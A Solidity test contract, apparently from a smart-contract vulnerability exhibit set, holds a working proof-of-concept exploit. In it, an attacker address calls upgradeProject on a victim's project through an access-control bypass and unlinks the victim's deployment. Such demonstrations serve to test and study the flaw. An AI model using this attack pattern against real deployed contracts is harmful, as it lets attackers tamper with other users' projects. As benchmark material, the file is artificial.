// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_234_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address worker = address(0xCAFE);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 reqId = _setupDeployment(victim, worker, pid);

        assertEq(blueprint.getDeploymentProof(reqId), "proof");
        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertEq(beforeIds.length, 1, "deployment not linked before attack");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (, , bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(afterIds.length, 0, "deployment still linked after attack");
    }

    function _setupDeployment(address victim, address worker, bytes32 pid)
        private
        returns (bytes32 reqId)
    {
        vm.prank(victim);
        reqId = blueprint.createProjectIDAndDeploymentRequest(
            pid, "proposal", "https://example.com"
        );

        vm.prank(worker);
        bool accepted = blueprint.submitDeploymentRequest(pid, reqId);
        assertTrue(accepted, "deployment not accepted");

        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof");
    }
}
